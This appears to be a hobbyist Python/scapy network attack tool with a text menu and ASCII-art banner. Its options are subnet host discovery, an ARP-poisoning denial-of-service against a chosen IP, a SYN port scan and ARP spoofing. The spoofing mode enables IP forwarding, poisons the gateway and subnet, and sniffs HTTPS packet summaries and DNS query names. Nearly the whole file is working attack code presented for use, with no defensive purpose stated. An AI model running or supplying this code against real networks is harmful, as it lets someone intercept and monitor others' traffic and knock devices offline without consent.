from scapy.all import *
import time
import os
import logging
import threading
def arp_spo():
    print('mode: arp_spoof')
    print('warning this scan is doing in getway [192.168.1.1] you can change it from code !!')
    time.sleep(2)
    os.system("sysctl -w net.ipv4.ip_forward=1")
    logging.getLogger("scapy.runtime").setLevel(logging.ERROR)
    targets = '192.168.1.0/24'
    getway = '192.168.1.1'
    def start_ip(targets,getway):
        while True:
            pkt_ar_ip = ARP(op=2, pdst=targets, hwdst='ff:ff:ff:ff:ff:ff', psrc=getway)
            send(pkt_ar_ip, verbose=False)
            time.sleep(1)
    def start_ge(getway,targets):
        while True:
            pkt_ar_ge = ARP(op=2, pdst=getway, hwdst='ff:ff:ff:ff:ff:ff', psrc=targets)
            send(pkt_ar_ge, verbose=False)
            time.sleep(1)
    th_f= threading.Thread(target = start_ip , args=(targets,getway) ,daemon=True)
    th_t= threading.Thread(target = start_ge , args=(getway,targets) ,daemon=True)
    th_f.start()
    th_t.start()
    def tcp_ip():
        sniff(count=1000, filter='tcp port 443' , prn= lambda x: x.summary())
    def udp_ip():
        sniff(count=1000, filter='udp port 53', prn= lambda x: x[DNSQR].qname.decode('utf-8'))
    th_f_t = threading.Thread(target=tcp_ip, daemon=True)
    th_s_u = threading.Thread(target=udp_ip, daemon=True)
    
    th_f_t.start()
    th_s_u.start()
def scan_net():
    print('warning try this again during there is some devices is sleep !!')
    print('this scan is doing in garway [192.168.1.1]')
    print('if the ip of getway is not [192.168.1.1] you can shange from setting !!')
    targets = '192.168.1.0/24'
    #-------pkt----------
    pkt_arp =ARP(pdst=targets)
    pkt_ether = Ether(dst='ff:ff:ff:ff:ff:ff')
    pkt_last = pkt_ether/pkt_arp
    #-------send--------
    answer , unanswer = srp(pkt_last, timeout=7, verbose=False)
    #------loop--------
    print('-------start scan-----------')
    for send, rec in answer:
        print(f'dev with ip {rec.psrc} with mac {rec.hwsrc}')
    print('end scanning on getway [192.168.1.1] ')
def dos():
    print('warning frist we scan the network')
    print('then we find the active devices')
    print('if the devices not exists in active dev you can write he ip address')
    print('warnning the scan is doing i getway with ip [192.168.1.1]')
    #---------pkt-----------
    tar = '192.168.1.0/24'
    pkt_ar = ARP(pdst=tar)
    pkt_et = Ether(dst='ff:ff:ff:ff:ff:ff')
    pkt_la = pkt_et/pkt_ar
    #-------send-----------
    ans , unans = srp(pkt_la, timeout=5,verbose=False)
    print('if dev is not here enter the ip do you want to do dos or try again during may dev is sleep now !!')
    print('-----------active dev-------------')
    for sen, re in ans:
        print(f'dev active with ip {re.psrc}  mac with {re.hwsrc}')
    print('-------------end scan-------------')
    line = '----------------------------------'
    print(line)
    print(line)
    print(line)
    enter_ip_dos = input('enter the ip do you want to do dos >> ')
    enter_ip_get = input('enter the ip of getway >> ')
    #-------pkt_dos-----------
    pkt_dos = ARP(pdst= enter_ip_dos, hwdst=getmacbyip(enter_ip_dos), psrc=enter_ip_get)
    print('---------------start dos ----------------------')
    #---------send_dos---------
    send(pkt_dos, loop=1000, inter=2)
def open_port():
    def scan_port(port, enter_ipv):
    
        print('--------------------------------------------------------------')
        #---------------pkt---------------------
        pkt_find_port = IP(dst=enter_ipv)/TCP(dport=port, flags='S')/Raw(load='hallo')
        #-----------------send-----------------
        answer_port = sr1(pkt_find_port, timeout=7, verbose=False)
        #----------------start scan------------
        if answer_port and answer_port.haslayer(TCP):
            if answer_port[TCP].flags == 18:
                print(f'open ports is {port} ')
            else:
                print(f'closed ports is {port} [x]')
        else:
            pass


    ports = [22, 23, 80 , 8080, 443, 4444]
    print('-----------------------------')
    print(ports)
    print('-----------------------------')
    while True:
        print('enter [q] if do you want to quit !!')
        enter_cho = input('do you want to add any port[y, n ] >> ')
        if enter_cho.lower() == 'y':
            enter_add =int(input('enter the ports do you want to add >> '))
            ports.append(enter_add)
            print(f'the ports is {ports}')
        elif enter_cho.lower() == "n":
            enter_ipv = input('enter the [ipv4] do you want to scan ports >>')
            for port in ports:
                scan_port(port, enter_ipv)
        elif enter_cho.lower() =="q":
            print('good bye@@')
            break
        else:
            print('please enter just [y, n, q] @@')
message = """
1- scan network 
2- dos 
3- open ports
4- quit
5- ARP spoofing

"""
art = '''                                               |[powered by karas]
					     bb         |[version [1]]
					    bbbb        |[karaseila555-eng]
					   bbbbbb       |[GOAST]
 					  bbbbbbbb      |BBBBBBBB
					 bbbbbbbbbb     |B
					bbbbbbbbbbbb    |B
				       bbbbbbbbbbbbbb   |B     BBBBBBBBB
                                      bbbbbbbbbbbbbbbb  |B             B 		
                                     bbbbbbbbbbbbbbbbbb |BBBBBBBBBBBBBBB
'''
print(art)
time.sleep(1)
while True:
    print('-----------------------------')
    print(message)
    print('-----------------------------')
    enter = input('enter the serve do you want >> ')

    if enter == '1':
        scan_net()
    elif enter == '2':
        dos()
    elif enter == '3':
        open_port()
    elif enter == '5':
        arp_spo()
    elif enter == '4':
        print('good bye @@')
        break
    else:
        print('please choice from 1 to 5')















